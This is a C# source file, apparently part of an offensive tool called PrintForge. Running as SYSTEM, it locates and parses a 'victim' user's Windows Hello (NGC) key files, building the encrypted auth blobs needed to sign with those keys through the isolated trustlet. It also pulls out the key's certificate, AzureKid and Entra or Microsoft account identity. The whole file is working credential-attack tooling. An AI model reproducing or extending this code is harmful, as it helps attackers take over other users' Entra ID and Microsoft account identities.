using Dahomey.Cbor;
using Dahomey.Cbor.Util;
using Shwmae;
using Shwmae.Ngc.ESS.Keys;
using Shwmae.Ngc.Interface.Keys;
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text.Json;

namespace PrintForge.Support {

    //  A victim NGC key discovered on disk, with everything the trustlet
    //  SignHash needs: the key's cache/alg/type, the vtl1 auth blob (its
    //  EncryptedKey CBOR), the AzureKid, and — for verification / a cloud
    //  identity — the public cert and any parsed Entra identity.
    internal sealed class NgcKeyInfo {
        public string KeyId;
        public string Name;
        public Algorithm Algorithm;
        public KeyType KeyType;
        public CacheType CacheType;
        public byte[] Vtl1AuthBlob;
        public X509Certificate2 Cert;      // public key (from the key's "cert")
        public string AzureKid;

        //  Populated when Name parses as "<idp>/<tenant>/<upn>" (Entra/MSA).
        public string Idp, TenantId, Email;
        public bool IsEntra => Name != null &&
            Name.StartsWith("login.windows.net/", StringComparison.OrdinalIgnoreCase);

        public bool IsEcc => Algorithm != Algorithm.RSA;
    }

    //  Enumerate a victim container's Keys\*.json.  Same parse Shwmae's
    //  NgcKeyESS does, minus the decryption — PrintForge unwraps via the
    //  released SEK instead.  Works for any key (login.windows.net Entra,
    //  login.live.com MSA, or any other NGC key) since the trustlet sign path
    //  is identical regardless of the key's audience.
    internal static class EntraKeyLocator {

        static string NgcRoot => Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.Windows),
            @"ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc");

        public const string EntraPrefix = "login.windows.net/";
        public const string MsaPrefix   = "login.live.com/";

        //  First key whose name starts with `prefix`, or null.
        public static NgcKeyInfo FindByPrefix(Guid victimContainer, string prefix) {
            foreach (var k in Enumerate(victimContainer))
                if (k.Name != null && k.Name.StartsWith(prefix, StringComparison.OrdinalIgnoreCase))
                    return k;
            return null;
        }

        public static IEnumerable<NgcKeyInfo> Enumerate(Guid victimContainer) {
            using (Impersonation.As("SYSTEM")) {
                var keysDir = Path.Combine(NgcRoot, victimContainer.ToString("B"), "Keys");
                if (!Directory.Exists(keysDir))
                    throw new DirectoryNotFoundException($"No Keys directory under {victimContainer:B}.");

                var results = new List<NgcKeyInfo>();
                foreach (var keyFile in Directory.EnumerateFiles(keysDir, "*.json")) {
                    NgcKeyInfo info;
                    try { info = Parse(keyFile); } catch { continue; }
                    if (info != null) results.Add(info);
                }
                return results;
            }
        }

        static NgcKeyInfo Parse(string keyFile) {
            using var doc = JsonDocument.Parse(File.ReadAllText(keyFile));
            var root = doc.RootElement;

            var name = GetStr(root, "name");
            if (name == null) return null;

            //  vtl1AuthBlob = Dahomey CBOR of the key's `encrypted` object,
            //  exactly as NgcKeyESS builds it for s_NgcIsoGetTpmKspKeyName /
            //  s_NgcIsoSignHash.
            var encrypted = root.GetProperty("encrypted").Deserialize<EncryptedKey>();
            var writer = new ByteBufferWriter();
            Cbor.Serialize(encrypted, writer);

            var info = new NgcKeyInfo {
                KeyId        = Path.GetFileNameWithoutExtension(keyFile),
                Name         = name,
                Algorithm    = (Algorithm)GetInt(root, "alg"),
                KeyType      = (KeyType)GetInt(root, "impl"),
                CacheType    = (CacheType)GetInt(root, "cacheType"),
                Vtl1AuthBlob = writer.WrittenSpan.ToArray(),
            };

            //  Public cert (for verification / AzureKid), when present.
            if (root.TryGetProperty("cert", out var certEl) && certEl.ValueKind == JsonValueKind.String) {
                info.Cert = new X509Certificate2(Convert.FromBase64String(certEl.GetString()));
                using var rsa = info.Cert.GetRSAPublicKey();
                if (rsa != null) {
                    var cng = CngKey.Import(rsa.ExportSubjectPublicKeyInfo(), CngKeyBlobFormat.GenericPublicBlob);
                    info.AzureKid = Convert.ToBase64String(
                        SHA256.HashData(cng.Export(CngKeyBlobFormat.GenericPublicBlob)));
                }
            }

            //  Entra/MSA identity, when the name parses that way.
            try {
                var id = Utils.ParseEntraKey(name);
                info.Idp = id.Idp; info.TenantId = id.TenantId; info.Email = id.Email;
            } catch { /* not an audience-style key name */ }

            return info;
        }

        static string GetStr(JsonElement o, string n)
            => o.TryGetProperty(n, out var v) && v.ValueKind == JsonValueKind.String ? v.GetString() : null;
        static int GetInt(JsonElement o, string n)
            => o.TryGetProperty(n, out var v) ? v.GetInt32() : 0;
    }
}
